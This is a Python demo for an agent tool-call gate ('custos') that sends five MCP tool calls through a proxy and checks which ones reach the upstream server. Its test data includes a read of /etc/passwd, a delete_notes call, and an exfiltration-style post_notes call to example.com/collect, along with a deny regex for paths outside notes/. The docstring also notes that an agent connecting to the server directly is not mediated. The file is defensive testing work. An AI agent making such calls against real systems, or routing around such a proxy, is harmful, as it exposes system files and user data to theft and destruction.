"""Second demo: the MCP proxy path, where a refused call never reaches the server.

The trading demo answers one question, "did the gate allow it". This answers the
other half, "did the allowed thing actually run, and did the refused thing
actually not". Both halves are needed before anything can be said about an agent
that has been told what to do by something other than its operator.

WHAT IT SHOWS
  Five tool calls, two forwarded and three refused:

    read_notes                      allowlisted, no arguments        -> forwarded
    read_file  notes/today.txt      allowlisted, path inside notes/  -> forwarded
    read_file  /etc/passwd          allowlisted tool, path outside   -> refused by rule
    delete_notes                    not allowlisted                  -> refused by allowlist
    post_notes https://example.com  not allowlisted                  -> refused by allowlist

  The third call is the interesting one: the tool is on the allowlist, so the
  allowlist alone would let it through. It is refused because the policy engine
  reads the arguments. A gate that only checked tool names would forward it.

  The upstream server appends a line to proxy_demo_calls.log every time it
  really executes a tool. After the session this demo reads that log back. The
  two forwarded calls appear in it and the three refused calls do not. That is
  the difference between "the gate said no" and "the action did not happen".

WHAT IT DOES NOT SHOW
  The proxy mediates only when it is the agent's sole path to the upstream
  server. Point an agent straight at that server and none of this applies. In
  the core's own terms that is exit class EX-4, and this demo is on the closed
  side of it only because the only route it offers is the proxy.
  The records here live in their own store, proxy_demo.db, which the anchor log
  does not cover. Their integrity is internal consistency plus this repository's
  history, not an external anchor. The anchored chain is the trading one.

Run it with:  python3 proxy_demo.py
Exit code 1 if any expectation fails.
"""
from __future__ import annotations

import asyncio
import json
import os
import sys

# Persistence has to be configured before any tenant is built, because each
# TenantContext resolves its audit backend from the environment at construction.
HERE = os.path.dirname(os.path.abspath(__file__))
AUDIT_DB = os.path.join(HERE, "proxy_demo.db")
POLICY_DB = os.path.join(HERE, "proxy_demo_policy.db")
CALL_LOG = os.path.join(HERE, "proxy_demo_calls.log")
RESULT_JSON = os.path.join(HERE, "proxy_demo.json")

os.environ["AUDIT_DB_PATH"] = AUDIT_DB
os.environ["POLICY_DB_PATH"] = POLICY_DB
os.environ["CUSTOS_CONTENT_RETENTION"] = "off"

from custos.action_gate import ActionGate  # noqa: E402
from custos.mcp_gate_adapter import CustosGateAdapter  # noqa: E402
from custos.mcp_proxy import McpProxy  # noqa: E402
from custos.mcp_stdio import mediated_session, python_upstream, upstream_env  # noqa: E402
from custos.policy_engine import PolicyAction, PolicyRule  # noqa: E402
from custos.tenant import TenantConfig, TenantManager  # noqa: E402

TENANT = "paperbot-proxy"
CLIENT = "paperbot-proxy-demo"
UPSTREAM = os.path.join(HERE, "proxy_upstream.py")

# What the operator allowed. Note that read_file is here and still gets refused
# below: the allowlist is a tool-level control, the rule is an argument-level one.
ALLOWED_TOOLS = {"read_notes", "read_file"}

CALLS = [
    {
        "label": "harmless read",
        "tool": "read_notes",
        "arguments": {},
        "expect_forwarded": True,
        "expect_rule": None,
    },
    {
        "label": "allowed tool, allowed argument",
        "tool": "read_file",
        "arguments": {"path": "notes/today.txt"},
        "expect_forwarded": True,
        "expect_rule": None,
    },
    {
        "label": "allowed tool, refused argument",
        "tool": "read_file",
        "arguments": {"path": "/etc/passwd"},
        "expect_forwarded": False,
        "expect_rule": "proxy_demo_path_outside_notes",
    },
    {
        "label": "destructive call, not allowlisted",
        "tool": "delete_notes",
        "arguments": {},
        "expect_forwarded": False,
        "expect_rule": "action_gate_tool_not_allowlisted",
    },
    {
        "label": "exfiltration call, not allowlisted",
        "tool": "post_notes",
        "arguments": {"url": "https://example.com/collect"},
        "expect_forwarded": False,
        "expect_rule": "action_gate_tool_not_allowlisted",
    },
]


def build_gate():
    tm = TenantManager()
    tm.register(TENANT, TenantConfig(tenant_id=TENANT))
    ctx = tm.get_strict(TENANT)

    gate = ActionGate(tm)
    gate.register_tools(TENANT, set(ALLOWED_TOOLS))

    # The engine matches against the serialized request, which is
    # "tool command {canonical args}". This rule refuses any path that does not
    # start with notes/, so an allowlisted read_file still cannot leave the tree.
    ctx.policy_engine.add_rule(
        PolicyRule(
            name="proxy_demo_path_outside_notes",
            pattern=r'"path":\s*"(?!notes/)',
            action=PolicyAction.DENY,
            reason="Path is outside notes/; this tool only reads the notes tree.",
        )
    )
    return tm, ctx, gate


def read_call_log():
    if not os.path.exists(CALL_LOG):
        return []
    with open(CALL_LOG, encoding="utf-8") as fh:
        return [json.loads(line) for line in fh if line.strip()]


def reset_demo_files():
    for path in (AUDIT_DB, POLICY_DB, CALL_LOG, RESULT_JSON):
        try:
            os.remove(path)
        except FileNotFoundError:
            pass


async def run_calls(proxy):
    """Open the mediated session and drive the five calls through it."""
    outcomes = []
    params = python_upstream(UPSTREAM, env=upstream_env())
    async with mediated_session(params, proxy) as upstream:
        offered = await upstream.list_tools()
        offered_names = sorted(t.name for t in offered.tools)
        for call in CALLS:
            outcome = await upstream.call_tool(call["tool"], call["arguments"])
            outcomes.append(
                {
                    "label": call["label"],
                    "tool": call["tool"],
                    "arguments": call["arguments"],
                    "forwarded": outcome.forwarded,
                    "rule": outcome.rule,
                    "reason": outcome.reason,
                    "record_hash": outcome.record_hash,
                    "trace_id": outcome.trace_id,
                }
            )
    return offered_names, outcomes


def main() -> int:
    reset_demo_files()
    tm, ctx, gate = build_gate()
    adapter = CustosGateAdapter(gate, client_id=CLIENT)
    proxy = McpProxy(adapter, tenant_id=TENANT)

    try:
        offered_names, outcomes = asyncio.run(run_calls(proxy))
    finally:
        adapter.close()

    executed = read_call_log()
    executed_tools = [e["tool"] for e in executed]
    executed_paths = [
        e["arguments"].get("path") for e in executed if e["tool"] == "read_file"
    ]

    chain = ctx.audit_chain
    verify_ok, verify_detail = chain.verify()
    records = [
        {
            "action": r.action,
            "triggered_rule": r.triggered_rule,
            "client_id": r.client_id,
            "trace_id": r.trace_id,
            "record_hash": r.record_hash,
        }
        for r in chain._backend.load_all()
    ]

    checks = []

    def check(name, ok, detail):
        checks.append({"check": name, "ok": bool(ok), "detail": detail})

    # The proxy's own account of each call.
    for call, outcome in zip(CALLS, outcomes):
        check(
            f"{call['label']}: forwarded is {call['expect_forwarded']}",
            outcome["forwarded"] == call["expect_forwarded"],
            f"forwarded={outcome['forwarded']} rule={outcome['rule']}",
        )
        if call["expect_rule"]:
            check(
                f"{call['label']}: refused by {call['expect_rule']}",
                outcome["rule"] == call["expect_rule"],
                f"rule={outcome['rule']}",
            )
        if not call["expect_forwarded"]:
            check(
                f"{call['label']}: refusal carries a record hash",
                bool(outcome["record_hash"]),
                f"record_hash={outcome['record_hash']}",
            )

    # The server's own account, which is the claim that matters.
    check(
        "upstream executed read_notes",
        "read_notes" in executed_tools,
        f"executed={executed_tools}",
    )
    check(
        "upstream executed the allowed path",
        "notes/today.txt" in executed_paths,
        f"paths={executed_paths}",
    )
    check(
        "upstream never executed the refused path",
        "/etc/passwd" not in executed_paths,
        f"paths={executed_paths}",
    )
    check(
        "upstream never executed delete_notes",
        "delete_notes" not in executed_tools,
        f"executed={executed_tools}",
    )
    check(
        "upstream never executed post_notes",
        "post_notes" not in executed_tools,
        f"executed={executed_tools}",
    )
    check(
        "every call produced a chain record",
        len(records) >= len(CALLS),
        f"records={len(records)} calls={len(CALLS)}",
    )
    check("chain verifies", verify_ok, str(verify_detail))

    passed = sum(1 for c in checks if c["ok"])
    failed = [c for c in checks if not c["ok"]]

    result = {
        "demo": "proxy path: a refused call never reaches the server",
        "generated_at_utc": __import__("datetime").datetime.now(
            __import__("datetime").timezone.utc
        ).strftime("%Y-%m-%dT%H:%M:%SZ"),
        "tenant": TENANT,
        "client_id": CLIENT,
        "allowed_tools": sorted(ALLOWED_TOOLS),
        "tools_offered_by_upstream": offered_names,
        "calls": outcomes,
        "upstream_executed": executed,
        "chain": {
            "backend": chain.backend_type,
            "records": len(records),
            "verify_ok": verify_ok,
            "verify_detail": str(verify_detail),
        },
        "checks": checks,
        "passed": passed,
        "failed": len(failed),
        "verdict": "PASS" if not failed else "FAIL",
        "not_shown": [
            "The proxy mediates only when it is the agent's sole path to the "
            "upstream server (exit class EX-4). An agent pointed straight at the "
            "server is not mediated by anything here.",
            "These records live in proxy_demo.db, which the anchor log does not "
            "cover. Their integrity is internal consistency plus this "
            "repository's history, not an external anchor.",
        ],
    }
    with open(RESULT_JSON, "w", encoding="utf-8") as fh:
        json.dump(result, fh, indent=2, sort_keys=True)
        fh.write("\n")

    print(f"proxy demo: {result['verdict']}  ({passed}/{len(checks)} checks)")
    for outcome in outcomes:
        mark = "forwarded" if outcome["forwarded"] else "refused  "
        rule = outcome["rule"] or "-"
        print(f"  {mark}  {outcome['tool']:<13} {rule}")
    print(f"  upstream executed: {executed_tools}")
    print(f"  chain: {len(records)} records, verify {'OK' if verify_ok else verify_detail}")
    for bad in failed:
        print(f"  FAILED: {bad['check']} ({bad['detail']})")

    return 0 if not failed else 1


if __name__ == "__main__":
    sys.exit(main())
